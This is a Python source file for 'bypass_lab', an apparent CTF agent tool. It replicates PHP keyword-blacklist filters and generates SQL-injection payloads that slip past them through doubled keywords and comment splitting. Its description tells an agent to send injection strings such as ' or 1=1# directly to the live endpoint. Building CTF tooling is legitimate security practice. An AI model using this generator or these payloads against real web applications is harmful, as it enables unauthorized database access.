"""过滤器绕过求解器（纯本地、确定性，不访问网络）。

CTF Web 题里一旦泄露了过滤器源码（例如 PHP 的 ``$blacklist`` + ``str_ireplace``），
“该发哪个 payload”就是一个可以求解的问题，不应该靠模型回忆技巧、更不应该靠猜。

``bypass_lab`` 做两件事：

1. ``verify``：把一个候选 payload 代入过滤器，告诉你过滤后真正到达后端的字符串；
2. ``solve``：给定“希望后端看到的 SQL 片段”，生成经过同一过滤器后仍然等价的
   候选 payload（双写 ``oorr``、注释拆分 ``sel/**/ect``）。
"""

from __future__ import annotations

import re
from typing import Any, Dict, List, Optional

from pydantic import BaseModel, Field

from ctf_tool.base import CtfBaseTool, ToolResult

COMMENT = "/**/"


def apply_filter(text: str, blacklist: List[str], ignore_case: bool = True) -> str:
    """复刻 PHP ``str_ireplace($blacklist, "", $text)`` 的语义。

    PHP 的数组替换按数组顺序逐项执行、非重叠、单趟扫描；``re.sub`` 的
    行为与之相同（从左到右、替换后从匹配串之后继续）。
    """
    result = text or ""
    flags = re.IGNORECASE if ignore_case else 0
    for token in blacklist or []:
        if not token:
            continue
        result = re.sub(re.escape(token), "", result, flags=flags)
    return result


def sql_normalize(text: str) -> str:
    """把 SQL 片段归一化到“引擎等价”形式：去注释、折叠空白、忽略大小写。"""
    text = re.sub(r"/\*.*?\*/", "", text or "", flags=re.DOTALL)
    text = re.sub(r"\s+", " ", text)
    return text.strip().lower()


def sql_equivalent(left: str, right: str) -> bool:
    return sql_normalize(left) == sql_normalize(right)


def _occurrences(text: str, tokens: List[str], ignore_case: bool = True) -> List[Dict[str, Any]]:
    """从左到右、最长优先地标记目标串里出现的黑名单词。"""
    ordered = sorted({token for token in tokens if token}, key=len, reverse=True)
    lowered = text.lower() if ignore_case else text
    found: List[Dict[str, Any]] = []
    index = 0
    while index < len(text):
        matched = None
        for token in ordered:
            probe = token.lower() if ignore_case else token
            if lowered.startswith(probe, index):
                matched = token
                break
        if matched is None:
            index += 1
            continue
        found.append({"start": index, "end": index + len(matched), "token": matched})
        index += len(matched)
    return found


def _variants(token: str) -> List[str]:
    """单个黑名单词的候选写法：原样 / 双写（标准构造）/ 注释拆分。

    双写不是 ``token+token``（那会被整段连续删除），而是 ``token[:k] + token + token[k:]``：
    删除中间那一份后，前后残片重新拼回原词。例如 ``or`` → ``oorr``，
    ``union`` → ``ununionion``，``select`` → ``seselectlect``。
    """
    variants = [token]
    if len(token) >= 2:
        # CTF 里约定的“双写”是在第 2 个字符后插入一份完整关键字：
        # select→seselectlect、union→ununionion、flag→flflagag、or→oorr。
        middle = 2 if len(token) >= 4 else max(1, len(token) // 2)
        middle = min(middle, len(token) - 1)
        order = [middle] + [k for k in range(1, len(token)) if k != middle]
        for cut in order:
            variants.append(token[:cut] + token + token[cut:])
    # 注释拆分只对“关键字”有意义；对 or/ro 这类运算符会把语义拆坏。
    if len(token) >= 4:
        for cut in range(1, len(token)):
            variants.append(token[:cut] + COMMENT + token[cut:])
    return variants


def solve_payloads(
    target: str,
    blacklist: List[str],
    ignore_case: bool = True,
    max_results: int = 8,
    max_combinations: int = 400,
) -> Dict[str, Any]:
    """生成一批经过过滤器后仍与 ``target`` 等价的 payload。"""
    occurrences = _occurrences(target, blacklist, ignore_case=ignore_case)
    if not occurrences:
        filtered = apply_filter(target, blacklist, ignore_case=ignore_case)
        candidates = [{"payload": target, "filtered": filtered}] if filtered == target else []
        return {"candidates": [item["payload"] for item in candidates], "details": candidates,
                "occurrences": [], "note": "目标串不含任何黑名单词，无需绕过。"}

    # 把目标串拆成“固定片段 + 黑名单词槽位”，只对槽位做组合。
    segments: List[Any] = []
    cursor = 0
    for occ in occurrences:
        segments.append(target[cursor:occ["start"]])
        segments.append(occ)
        cursor = occ["end"]
    segments.append(target[cursor:])

    slot_variants: List[List[str]] = [
        _variants(segment["token"]) for segment in segments if isinstance(segment, dict)
    ]

    results: List[Dict[str, Any]] = []
    seen = set()

    def build(index: int, chosen: List[str]) -> None:
        if len(results) >= max_combinations:
            return
        if index == len(slot_variants):
            pieces: List[str] = []
            slot = 0
            for segment in segments:
                if isinstance(segment, str):
                    pieces.append(segment)
                else:
                    pieces.append(chosen[slot])
                    slot += 1
            candidate = "".join(pieces)
            filtered = apply_filter(candidate, blacklist, ignore_case=ignore_case)
            if candidate not in seen and sql_equivalent(filtered, target):
                seen.add(candidate)
                results.append({"payload": candidate, "filtered": filtered})
            return
        for variant in slot_variants[index]:
            chosen.append(variant)
            build(index + 1, chosen)
            chosen.pop()

    build(0, [])
    # 稳定排序：优先纯双写（不引入注释，兼容性最好），其次注释拆分，然后按长度。
    # 不加入字符串比较作为次序键，保证“标准双写”（每个词取 len//2 切点）排在前面。
    results.sort(key=lambda item: (item["payload"].count(COMMENT), len(item["payload"])))
    return {
        "candidates": [item["payload"] for item in results[:max_results]],
        "details": results[:max_results],
        "occurrences": [{"token": occ["token"], "at": occ["start"]} for occ in occurrences],
        "note": "" if results else "未找到等价候选；确认黑名单顺序或替换语义是否与假设一致。",
    }


class BypassLabArgs(BaseModel):
    blacklist: List[str] = Field(default_factory=list, description="过滤器黑名单/关键词列表，例如 [\"select\",\"union\",\"flag\",\"or\",\"ro\",\"where\"]")
    target: Optional[str] = Field(default=None, description="希望后端实际收到的 SQL 片段，例如 union select 1,2,3#")
    payload: Optional[str] = Field(default=None, description="要代入过滤器验证的候选 payload；可与 target 同时给出以判断是否等价")
    ignore_case: bool = Field(default=True, description="过滤器是否大小写不敏感（str_ireplace 为 True）")
    max_results: int = Field(default=8, ge=1, le=30, description="最多返回多少个候选")


class BypassLabTool(CtfBaseTool):
    name = "bypass_lab"
    description = (
        "关键词黑名单绕过求解器（纯本地计算，不访问网络）。仅在**确实观察到黑名单/过滤源码**时使用"
        "（如 SQL 注入的 select/union/or），用 target 生成过滤后仍等价的候选（双写、注释拆分），"
        "或用 payload 验证过滤后真正到达后端的字符串。"
        "**不要凭空假设 WAF/黑名单**：若没看到过滤源码、且目标只是普通登录/SQL，应直接把载荷发到真实端点"
        "（如 check.php?username=' or 1=1#），而不是调用本工具。"
        "不适用于 str_replace 字符串替换（改变序列化长度、字符替换）或正则拦截类过滤器。"
    )
    args_schema = BypassLabArgs

    def run(self, **kwargs: Any) -> ToolResult:
        args = self.args_schema(**kwargs)
        if not args.target and not args.payload:
            return ToolResult(ok=False, error="target 与 payload 至少提供一个。")
        if not args.blacklist:
            return ToolResult(ok=False, error="blacklist 不能为空；请从泄露的过滤器源码中提取关键词。")

        payload = args.payload
        if payload is not None:
            filtered = apply_filter(payload, args.blacklist, ignore_case=args.ignore_case)
            removed = [token for token in args.blacklist
                       if re.search(re.escape(token), payload, flags=re.IGNORECASE if args.ignore_case else 0)]
            info: Dict[str, Any] = {
                "payload": payload,
                "filtered": filtered,
                "removed_tokens": removed,
                "length_delta": len(filtered) - len(payload),
            }
            if args.target:
                info["equivalent_to_target"] = sql_equivalent(filtered, args.target)
            lines = [
                f"payload : {payload}",
                f"过滤后  : {filtered}",
                f"被删词  : {', '.join(removed) if removed else '(无)'}",
            ]
            if args.target:
                verdict = "等价" if info["equivalent_to_target"] else "不等价"
                lines.append(f"与 target 相比: {verdict}（target = {args.target}）")
            if payload != filtered and payload.strip() == filtered.strip():
                lines.append("提示: 过滤后与原文完全相同，说明该 payload 不含黑名单词。")
            return ToolResult(ok=True, output="\n".join(lines), metadata=info)

        solved = solve_payloads(
            target=str(args.target),
            blacklist=args.blacklist,
            ignore_case=args.ignore_case,
            max_results=args.max_results,
        )
        candidates: List[str] = solved["candidates"]
        if not candidates:
            return ToolResult(ok=True, output=f"未找到等价候选。{solved.get('note', '')}",
                              metadata={"candidates": [], "occurrences": solved["occurrences"]})
        lines = [f"target : {args.target}", f"黑名单 : {', '.join(args.blacklist)}", "候选 payload（过滤后等价）:"]
        for index, item in enumerate(solved["details"], start=1):
            lines.append(f"  {index}. {item['payload']}   ->   {item['filtered']}")
        lines.append("提示: 直接把候选放进原请求参数（不要额外加引号或转义），并保留原有方法/编码/会话。")
        return ToolResult(
            ok=True,
            output="\n".join(lines),
            metadata={
                "candidates": candidates,
                "details": solved["details"],
                "occurrences": solved["occurrences"],
            },
        )
